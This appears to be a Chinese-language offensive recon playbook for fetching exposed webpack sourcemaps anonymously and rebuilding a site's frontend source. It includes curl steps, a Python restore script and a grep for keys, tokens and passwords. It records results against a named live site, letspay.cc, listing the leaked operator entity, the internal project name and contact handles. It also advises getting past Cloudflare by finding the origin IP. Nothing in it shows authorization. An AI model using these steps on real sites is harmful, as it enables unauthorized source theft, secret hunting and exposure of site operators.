# SPA sourcemap 匿名可下载 → 完整前端源码还原（注释里的实体名 / 内部工程名 / 旧联系方式）

## 适用面与前置
- 目标为 webpack（或 webpack 兼容）构建的 SPA/Vue/React 前端，生产包未剥离 sourcemap。
- 匿名可达，无需任何凭据/Referer/Cookie；经 CDN 前置时直连站点域名即可。
- 本机有 HTTP 代理时**必须** `--noproxy '*'`，否则会拿到代理页或被 TLS 重置，导致假阴性。

## 步骤

### 0) 取首页 HTML，定位主 bundle
```bash
curl -sk --noproxy '*' https://TARGET/ -o index.html
grep -oE '(src|href)="[^"]+\.js"' index.html
```

### 1) 看 bundle 末尾是否声明 sourceMappingURL
```bash
curl -sk --noproxy '*' https://TARGET/js/app.<hash>.js -o app.js
tail -c 200 app.js
# 期望：//# sourceMappingURL=app.<hash>.js.map
```

### 2) 匿名取 map（先 -I 看头，再落盘）
```bash
curl -skI --noproxy '*' https://TARGET/js/app.<hash>.js.map
# 判据：HTTP/1.1 200，Content-Type: application/octet-stream，
#       Content-Length 数十万字节级，带 Etag
curl -sk --noproxy '*' https://TARGET/js/app.<hash>.js.map -o app.js.map
head -c 80 app.js.map     # 必须 '{' 开头，否则是 SPA 兜底 HTML
```

### 3) 解析 sources / sourcesContent，逐文件还原
```python
import json, os, sys

m = json.load(open('app.js.map'))
src = m.get('sources', [])
con = m.get('sourcesContent') or []
print('sources=%d sourcesContent=%d' % (len(src), len(con)))

os.makedirs('restored', exist_ok=True)
for i, (p, c) in enumerate(zip(src, con)):
    if not c:
        continue
    rel = p.replace('webpack:///', '').replace('webpack://', '').lstrip('./')
    rel = rel.replace('..', '_').replace('/', '_')
    open('restored/%03d_%s' % (i, rel), 'w', encoding='utf-8').write(c)
```

### 4) 在还原源码里 grep 高价值串
```bash
grep -rniE '<!--|LIMITED|copyright|©|t\.me|@[a-z0-9_-]+\.(com|cc|io)|api[_-]?key|secret|token|password|https?://[a-z0-9.-]+' restored/ | head -100
```
重点看 `.vue` 模板里的 `<!-- ... -->`：构建期不剔除注释，线上渲染已删除的内容在源码里仍是原文。

## 判据
1. 线上 bundle 末尾存在 `//# sourceMappingURL=`。
2. `.map` 匿名返回 200，且为合法 JSON（首字节 `{`），不是 SPA 兜底的 index.html。
3. `sources` 与 `sourcesContent` 条数 1:1，能还原出真实 `.vue` / `.js` 文件；文件数与组件/路由规模吻合。
4. 注释或模板中出现线上已不可见的信息（实体名、旧联系方式、未上线入口）即为泄露成立。

## 实测结果（letspay.cc，2026-11-10，task#117）
- `GET /js/app.5a28cb79.js` 末尾：`//# sourceMappingURL=app.5a28cb79.js.map`
- `GET /js/app.5a28cb79.js.map` → `200`，`Content-Length: 245011`，`Content-Type: application/octet-stream`，`Etag: "66f539b8-3bd13"`
- 解析：`sources=121`、`sourcesContent=121`，去重还原 **69 个**原始 Vue 源文件
- `WebFooter.vue` / `MobileFooter.vue` 模板保留注释原文 `<!-- <span>KRISTECH LIMITED 2022-2024</span> -->`（2 处）→ 运营公司实体名
- `index.html` 的 noscript 泄露内部工程名 `88wallet`
- 新旧联系方式并存：线上 `t.me/Letspay2026`，源码里 `t.me/LetsPayhk`
- 该面**未**发现 API 路径或写死密钥 → 严重度 low，别在这里过度投入；价值在于拿到源码后回到接口面做有依据的审计

## 失败常见原因
- **404/403**：nginx/CDN 按扩展名拦 `.map`；试 `?`、`%3f`，或从 TLS 证书/子域找源站 IP 用 Host 头直打，绕过 Cloudflare 的静态拦截。
- **200 但 text/html**：SPA 兜底路由把不存在路径返回首页，属假阳性；务必校验首字节与 Content-Type。
- **sourcesContent 为空**：构建输出只保留 `sources` 路径，价值降级为目录结构/文件命名，仍可用于猜接口模块。
- **还原 0 个文件**：多段 map（`sections[]`），需递归解析 `sections[].map.sources/sourcesContent`。
